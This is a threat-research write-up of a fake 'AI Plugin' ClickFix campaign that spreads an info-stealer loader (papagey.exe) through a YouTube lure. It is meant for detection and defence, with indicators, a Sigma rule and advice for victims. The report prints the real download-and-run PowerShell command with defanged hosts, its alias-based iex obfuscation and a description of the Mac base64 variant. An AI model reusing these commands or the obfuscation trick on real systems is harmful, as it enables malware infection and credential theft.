# Fake "AI Plugin" Pages Copy a Hidden ClickFix Command That Installs an Info-Stealer on Windows

Category: infrastructure-setup-patterns  
Published: 2026-12-17  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-ai-plugin-clickfix

A fake "AI Plugin" page gives Windows and Mac users one short line to paste into PowerShell or the Mac Terminal. The line on the page names `claude[.]com`, but the Copy button puts a different command on the clipboard, one that downloads a script from another host and runs it.

On Windows that script downloads a program called papagey.exe and tries to start it. From its decoded strings I judge papagey.exe to be a loader for an info-stealer. A public write-up of one infection traces the page back to a YouTube video that promises ChatGPT Plus for free.

![hand\-drawn diagram from a youtube video over a guide page and a fake plugin page to the visitor\'s pc and papagey\.exe](images/1613f49260e2.png)

*The path on Windows\. Dashed steps were not seen\. The write\-up says the video\'s link led to the fake page and names no guide page*

## The lure

The video, "How to Get ChatGPT Plus for FREE in 2026 (GPT-6.2 Astra + Full Guide)", went up on 2026-12-07 and was still public on 2026-12-12.

Its description links to a "setup guide" on `rekonise[.]com`, which keeps the next link locked until the viewer subscribes to the channel, then likes and comments on the video.

![link unlock page with the subscribe step the like and comment step and the locked link marked](images/6469b1e010af.png)

*The guide page on 2026\-12\-12\, user name covered\. \(1\) Subscribe\. \(2\) Like and comment\. \(3\) The link stays locked until both are done*

The write-up, a public GitHub repository named fake-ai-plugin-infostealer, says the link in the description led to `plugin-share[.]net` and does not mention the guide page.

In December `plugin-share[.]net` and `my-pluginshare[.]net` served the same page, titled "AI Plugin" with the line "One plugin. Every AI.", and an earlier version sat on `share-plugins[.]com` in November. The page I loaded from `my-pluginshare[.]net` on 2026-12-12 promises "Full API access with no usage limits" and has one command for Windows and one for the Mac.

## The command

The page gets its commands from its own address `/api/install`. The answer holds two texts for each system, one to show and one to copy.

![fake ai plugin page above the stored answer that holds the display text and the copy text for each system](images/1105824ce2f9.png)

*Top\, the lines shown for Windows \(1\) and the Mac \(3\)\, and the button \(2\)\. Bottom\, what is copied\, with line breaks added and the address defanged*

The switch happens in this part of the page source:

![javascript in a code editor with the lines that write the copy text to the clipboard marked](images/aa423171143b.png)

*The page\'s source in a code editor\, with my note on line 1403\. Two long lines run out of the picture*

Line 1403 picks up the text meant for copying and line 1394 puts it on the clipboard. Line 1404 reports each copy, together with the system, to the page's own `/api/track` address, so whoever runs the page can count how often the button is used.

A Windows user who presses the button ends up with this command:

```
irm dev-gitools[.]pro|&(gal -d *e-Ex*)
```

`irm` downloads a text and the rest of the line runs it. `gal -d *e-Ex*` asks PowerShell for the alias of any command whose full name contains "e-Ex" and gets `iex`, the alias of `Invoke-Expression`, so the command does the same as this one:

```
irm dev-gitools[.]pro | iex
```

It runs whatever text the host sends back. Looking up `iex` with `gal` keeps the word itself out of the command, probably to get past people and tools that search for it.

The Mac command hides its content in base64, which CyberChef turns back into a readable command:

![cyberchef with a base64 input and the decoded curl command marked](images/34892a5a4457.png)

*The base64 text from the Mac command in CyberChef\. The second recipe step only defangs the address\. Don\'t run the input*

Once decoded, it downloads a script from `appload19[.]tools` and runs it in bash. The November page copied the same two kinds of command, with `supportpromo[.]shop` for Windows and `getpkg0[.]tools` for the Mac.

## The scripts

`dev-gitools[.]pro` sends the Windows script over plain HTTP. When I ran it in a sandbox on 2026-12-12, it downloaded a ZIP archive, unpacked papagey.exe from it and called `Start-Process`, which the sandbox logs and blocks. These are the lines that unpack and start the program:

![powershell in a code editor with the lines that unpack the archive and start the program marked](images/c58167420f85.png)

*Lines 270 to 290 of the Windows script in a code editor\, with my notes on lines 273 and 289*

The script calls itself "Package Setup" and prints progress messages like an installer. It hides errors from the call that starts the program, so "Application started" appears even if the start fails.

The archive comes from a path on the same host that starts with `/aiplug/`, and papagey.exe is the only file in it. The write-up lists an archive and a papagey.exe with other sizes, so the infected computer got different files from mine:

| File | Size of my copy | In the write-up |
|---|---|---|
| Windows script | 10,966 bytes | not compared |
| Mac script | 2,255 bytes | not compared |
| ZIP archive | 588,707 bytes | 631,433 bytes |
| papagey.exe | 840,192 bytes | 895,488 bytes |

urlscan.io stored a copy of the Windows script on 2026-12-07, 10,954 bytes long. Comparing it with mine line by line shows what changes from one copy to the next.

![two copies of a powershell script side by side in a code editor with the differing names coloured](images/b7a50fe6a88e.png)

*Lines 19 to 29 of the Windows script in copies from 2026\-12\-07 and 2026\-12\-12\. Red and green mark what differs*

The host name is cut into parts at other places, and the variables, the folder, the ZIP file and the last part of the download address get new random names. Everything else is the same, so the hash of the script finds only one copy, while the `/aiplug/` folder and the file `session.log` under `%TEMP%` appear in both. At the end the script tries to remove the ZIP file and its folder under `%LOCALAPPDATA%` and leaves `session.log` behind.

The Mac script is a copy of a developer tool's installer under a made-up name, and urlscan.io stored the same file on 2026-12-07. It asks for an archive that returned a 404 error for both kinds of Mac processor, arm64 and x64, and further on it depends on a variable that is never set, so it cannot finish. I take it for a decoy that the host sends to visitors that are not a Mac.

Public scans of the host show more bash scripts at short random paths, posing as installers named Korcore, Ranlink and Lomkit. The one I fetched is among them, and its archive address is shaped like a GitHub release download.

## The payload

I read papagey.exe on a REMnux analysis machine, in a copy that matches the one from the sandbox run. This is its SHA-256:

```
bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274
```

These are some of the decoded strings and how I read them:

| Decoded from papagey.exe | My reading |
|---|---|
| The path of dllhost.exe, a standard Windows program, and the Windows functions that write code into another process and start it there | A loader that starts dllhost.exe and injects a library into it |
| The server name `tech-nano-plugins[.]net` next to the names of Windows web functions and the word POST, with port 443 | Stolen data probably goes to this server |

The library inside papagey.exe, which I rebuilt from the program, is in my judgement an info-stealer. I have high confidence in the type, but I could not name the family, recover the order of the injection steps or find a web path for the server.

According to the write-up, sessions taken from the infected computer were used about four hours later to post fake crypto-casino ads.

## Infrastructure

The November page and the December page each have their own pair of script hosts, one for Windows and one for the Mac, and name them in their `/api/install` answers.

![hand\-drawn board of the november and december pages with their windows and mac script hosts](images/96391b7fb6c2.png)

*Which script hosts the copied lines of each page point to\. The dashed host shares only the folder name*

The folder name `/aiplug/` leads to a third Windows host, `plugin-tool[.]pro`, which had addresses in a folder of that name in public scans from 2026-12-01. The two stored scans hold only an error page and a block page, so the tie is a weak one.

The table lists the registration records and the state of each host on 2026-12-12.

| Host | Registered | Registrar | State |
|---|---|---|---|
| `share-plugins[.]com` | 2026-11-13 | NameSilo | 522 error |
| `plugin-share[.]net` | 2026-12-03 | Internet Domain Service BS | did not resolve |
| `my-pluginshare[.]net` | 2026-12-07 | Internet Domain Service BS | served the fake page |
| `supportpromo[.]shop` | 2025-11-23 | REG.RU | name servers read as expired |
| `plugin-tool[.]pro` | 2026-11-30 | Eranet | name servers read as domain-suspended |
| `dev-gitools[.]pro` | 2026-12-03 | Eranet | served the Windows script |
| `getpkg0[.]tools` | 2026-11-08 | Dynadot | on hold at the registry, no name servers |
| `appload19[.]tools` | 2026-11-30 | Dynadot | served the Mac script |
| `tech-nano-plugins[.]net` | 2026-12-04 | SGADDRESS PTE. LTD. | not contacted |

On 2026-12-17 all three page hosts resolved, `plugin-share[.]net` among them.

![timeline of nine hosts with registration dates and first public scans in november and december 2026](images/7fa92cf6a2f0.png)

*When nine of the hosts were registered and first seen in a public scan on record\. A scan date is not the first day of use*

Public scans of the page and script hosts in the table begin within six days of registration, except for `supportpromo[.]shop`, which was about a year old at its first scan.

`my-pluginshare[.]net` was registered at 16:55 UTC, about 55 minutes after the video went up, so the guide's link probably led somewhere else at first. A public scan of the host on 2026-12-08 carried a tracking tag in its address that resembles the name of the video's channel but does not match it.

The front page of `appload19[.]tools` is almost empty, and searching urlscan.io for its hash turns up other hosts with the same page.

![urlscan search for a page hash with thirteen results on four hosts and one row of each marked](images/4f1eba11f461.png)

*The search on 2026\-12\-24\, last 30 days only\. \(1\) The Mac script host\. \(2\) Hosts from the other case\. Don\'t open the addresses*

On 2026-12-12 the same search returned scans of six domains, and four of them are delivery hosts from [windows-defender-cc-lure-repos](../windows-defender-cc-lure-repos/), a case about lure repositories on GitHub. The two campaigns may therefore use the same delivery back end, run by one group or rented out to several, but the evidence is weak, because an almost empty page says little about who made it.

Two more loader script hosts, `devtool[.]ruball[.]cl` and `installs78[.]tools`, were added to the indicator list on 2026-12-22.

## Reach

I found no figure for how many people ran the command. The closest ones are the counters of the guide page and the video, and they count unlocks and views.

On 2026-12-12 the guide page had 965 unlocks and 4,515 views, which its picture under The lure shows as 4.5K, and the video had 10,341 views. An unlock means that somebody was handed the hidden link, and whether that link leads to the fake page is open. The write-up describes one infected computer.

## Recap

The numbers are the same as in the first drawing.

1. A YouTube video promises ChatGPT Plus for free and links to a guide page, which asks for a subscription, a like and a comment.
2. According to the write-up, the link in the video's description led to a fake "AI Plugin" page.
3. The page shows a line with `claude[.]com`, and its Copy button puts another command on the clipboard, which the visitor pastes into PowerShell.
4. The command fetches a script from `dev-gitools[.]pro` and runs it.
5. The script downloads a ZIP archive with papagey.exe from the same host.
6. It unpacks papagey.exe and tries to start it.
7. Going by its strings, papagey.exe is built to inject an info-stealer into dllhost.exe.
8. Stolen data probably goes to `tech-nano-plugins[.]net`.

The hosts changed between November and December and the form of the Windows command did not, so search PowerShell logs for `gal -d *e-Ex*` as well as for the host names.

## Detection

These rows come from the page, the two scripts and the strings of papagey.exe. The write-up reports two of them on the infected computer, the copied command in the PowerShell history and `session.log` under `%TEMP%`.

### Endpoint artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)`, where `gal -d *e-Ex*` stays the same when the host changes |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `Package Setup`, `Expand-Archive`, `Start-Process` and `Application started` in one script |
| Sysmon | 11 | `Image`, `TargetFilename` | `powershell.exe` writing `session.log` into a folder with a random name under `%TEMP%` |
| Sysmon | 11 | `Image`, `TargetFilename` | `powershell.exe` writing `papagey.exe` |
| Sysmon | 1 | `Image` | `papagey.exe` |
| Sysmon, set to record SHA-256 | 1 | `Hashes` | `bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274` |
| Sysmon | 1 | `ParentImage`, `Image` | `papagey.exe` starting `dllhost.exe`, inferred from the strings of the program |
| Terminal history of a Mac | none | Command | `echo` with a base64 text that goes into `base64` and decodes to `appload19[.]tools` or `getpkg0[.]tools` |

### Network artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| Sysmon | 22 | `Image`, `QueryName` | `powershell.exe` asking for `dev-gitools[.]pro` or `supportpromo[.]shop` |
| Web proxy | none | URL | `dev-gitools[.]pro` over plain HTTP, then a path on the same host that starts with `/aiplug/` |
| Web proxy that reads encrypted traffic | none | URL | `/api/install` and then `/api/track` on one of the fake plugin page hosts listed under Indicators |
| DNS server | none | Query name | `appload19[.]tools` or `getpkg0[.]tools`, asked for by a Mac |
| Sysmon | 22 | `QueryName` | `tech-nano-plugins[.]net`, decoded from the program and never seen in use |

### Sigma rules

Downloaded Text Run Through a Wildcard Command Lookup, for the first endpoint row. I ran it over the text of the commands. It matches the copied command of this page in all three collected forms and none of 8,011 ordinary PowerShell scripts.

```yaml
title: Downloaded Text Run Through a Wildcard Command Lookup
id: f79eb162-a46a-4c94-bb1b-785414cf26b8
status: experimental
description: |
    A script block downloads with the REST download command of PowerShell and runs a command that it finds with a wildcard.
    The letters beside the wildcard fit the command that runs text, so the whole name of that command never appears.
author: LOLHub
date: 2026-12-26
license: CC-BY-4.0
tags:
    - attack.execution
    - attack.stealth
    - attack.t1059.001
    - attack.t1204.004
    - attack.t1027.010
    - lolhub.readme-paste-trap
    - groundwork.windows-defender-cc-lure-repos
    - groundwork.fake-ai-plugin-clickfix
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection_lookup:
        ScriptBlockText|re|i: '&[^!-~]*\([^!-'')-~]*(gcm|gal|Get-Command|Get-Alias)[^!-~]'
    selection_name:
        ScriptBlockText|re|i:
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+i[eknoprsvx-]*([*?]|\[[^\]]+\])[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+([*?]|\[[^\]]+\])[eikopr][-eiknoprsx][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+([*?]|\[[^\]]+\])(nv|vo|s[is]|xp|-e)[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+([*?]|\[[^\]]+\])[eiknoprsvx-]?([*?\[][*?\[\]eiknoprsvx-]*)?[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+i[eknoprsvx-]*([*?]|\[[^\]]+\])[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])[eikopr][-eikn][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])[eikopr][oprsx][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])(nv|vo|s[is])[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])(xp|-e)[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])[eiknoprsvx-]?[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+[*?][eiknoprsvx-]?[*?\[][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+\[[^\]]+\][eiknoprsvx-]?[*?\[][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
    selection_piped:
        ScriptBlockText|re|i: '\b(irm|Invoke-RestMethod)\b[^;\r\n]*\|[^!-~]*&[^!-~]*\('
    selection_first:
        ScriptBlockText|re|i: '&[^!-~]*\([^)\r\n]*\)[^;|\r\n]*\b(irm|Invoke-RestMethod)\b'
    condition: selection_lookup and selection_name and (selection_piped or selection_first)
falsepositives:
    - Training, test and hunting scripts that hold this trick as text
    - Scripts that look up another command with a wildcard and a few letters that fit too
    - Long scripts that download, call a command they looked up by its full name, and list files with a wildcard in another called bracket
level: medium
```

## Defense

**If you ran the command**

- Take the computer off the network. From a different device that you trust, change the passwords you used or saved in its browsers, starting with e-mail and banking, and sign out every other session.
- Treat every site where you were signed in on that computer as exposed, since the write-up describes stolen sessions being used within hours.
- Reinstall Windows if you can, because not everything the program does is known.
- On a Mac, take the same steps with the passwords and sessions and have the computer checked, because I have not seen the answer that a real Mac gets.

**For defenders**

- Search proxy and DNS logs for `plugin-share[.]net`, `my-pluginshare[.]net`, `share-plugins[.]com`, `dev-gitools[.]pro`, `plugin-tool[.]pro`, `supportpromo[.]shop`, `appload19[.]tools`, `getpkg0[.]tools`, `devtool[.]ruball[.]cl`, `installs78[.]tools` and `tech-nano-plugins[.]net`. Finding nothing does not prove that a computer is clean.
- Search files for papagey.exe by name as well as by the SHA-256 above, because the write-up's copy has the same name and different bytes.
- Look for papagey.exe starting dllhost.exe, the injection target named in its strings.
- Warn users about pages that want a command pasted into PowerShell or Terminal for an AI subscription, and tell them that a Copy button can copy something other than the text on the screen.

## Background

The lead to this campaign came from the public repository fake-ai-plugin-infostealer, the write-up of one infection cited above.

## Unknowns

papagey.exe never ran here and its server was not contacted, so the injection into dllhost.exe, the info-stealer and the role of `tech-nano-plugins[.]net` come from decoded strings. The Mac script was read without running it.

Still open are where the guide's hidden link leads, what a real Mac receives, which malware family this is, who runs these hosts, who posted the video and how many people ran the command. I did not check the write-up's own account.

## Notes

- A fake plugin page host serves the page with the Copy button, and a loader script host serves the script that the copied command fetches. The decoded server name is the one read out of papagey.exe.
- The SHA-256 of papagey.exe on this page comes from the copy the analysis machine received on 2026-12-12. The write-up's archive and program have other hashes, and I can't show that both programs were built from the same code.

## Indicators

You can find all 11 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `tech-nano-plugins[.]net` | domain | decoded server name |
| `dev-gitools[.]pro` | domain | loader script host |
| `supportpromo[.]shop` | domain | loader script host |
| `plugin-tool[.]pro` | domain | loader script host |
| `appload19[.]tools` | domain | loader script host |
| `getpkg0[.]tools` | domain | loader script host |
| `devtool[.]ruball[.]cl` | domain | loader script host |
| `installs78[.]tools` | domain | loader script host |
| `my-pluginshare[.]net` | domain | fake plugin page host |
| `plugin-share[.]net` | domain | fake plugin page host |
| `share-plugins[.]com` | domain | fake plugin page host |
